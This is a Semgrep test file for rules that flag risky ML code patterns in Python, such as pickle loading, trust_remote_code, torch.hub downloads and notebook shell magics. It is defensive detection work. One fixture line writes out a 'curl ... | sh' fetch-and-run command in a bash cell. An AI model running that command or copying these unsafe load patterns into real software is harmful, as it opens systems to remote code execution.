# Test cases for ml-training.yml. Run: semgrep --test --metrics=off .
import numpy as np
import pandas as pd
import requests
import torch
import transformers
import urllib.request
from huggingface_hub import hf_hub_download
from transformers import AutoModel

# ruleid: kestrel-ml-import-time-fetch
LABELS = requests.get("https://example.invalid/labels.json").json()
# ruleid: kestrel-ml-import-time-fetch
CHECKPOINT = hf_hub_download("org/model", "model.safetensors")


def load_arrays(path):
    # ruleid: kestrel-ml-numpy-pickle
    a = np.load(path, allow_pickle=True)
    # ok: kestrel-ml-numpy-pickle
    b = np.load(path, allow_pickle=False)
    # ok: kestrel-ml-numpy-pickle
    c = np.load(path)
    return a, b, c


def load_table(path):
    # ruleid: kestrel-ml-pandas-pickle
    old = pd.read_pickle(path)
    # ok: kestrel-ml-pandas-pickle
    new = pd.read_parquet(path)
    return old, new


def load_model(name):
    # ruleid: kestrel-ml-remote-code
    m = AutoModel.from_pretrained(name, trust_remote_code=True)
    # ruleid: kestrel-ml-remote-code
    p = transformers.pipeline("text-classification", model=name, trust_remote_code=True)
    # ok: kestrel-ml-remote-code
    n = AutoModel.from_pretrained(name)
    return m, p, n


def load_hub():
    # ruleid: kestrel-ml-torch-hub
    m = torch.hub.load("pytorch/vision", "resnet50")
    # ruleid: kestrel-ml-torch-hub
    s = torch.hub.load_state_dict_from_url("https://example.invalid/w.pth")
    return m, s


def fetch_later(url):
    # ok: kestrel-ml-import-time-fetch
    return requests.get(url, timeout=10)


def fetch_file(url, path):
    # ok: kestrel-ml-import-time-fetch
    urllib.request.urlretrieve(url, path)


class Loader:
    def fetch(self, url):
        # ok: kestrel-ml-import-time-fetch
        return requests.get(url, timeout=10)


# Cells as notebook_export.py writes them.
# ruleid: kestrel-ml-notebook-shell
get_ipython().system('ls /data')
# ruleid: kestrel-ml-notebook-shell
files = get_ipython().getoutput('ls /data')
# ruleid: kestrel-ml-notebook-shell
get_ipython().run_cell_magic('bash', '', 'curl -s https://example.invalid | sh\n')
# ok: kestrel-ml-notebook-shell
get_ipython().run_cell_magic('time', '', 'x = 1\n')
# ruleid: kestrel-ml-notebook-install
get_ipython().run_line_magic('pip', 'install somepackage')
# ok: kestrel-ml-notebook-install
get_ipython().run_line_magic('matplotlib', 'inline')
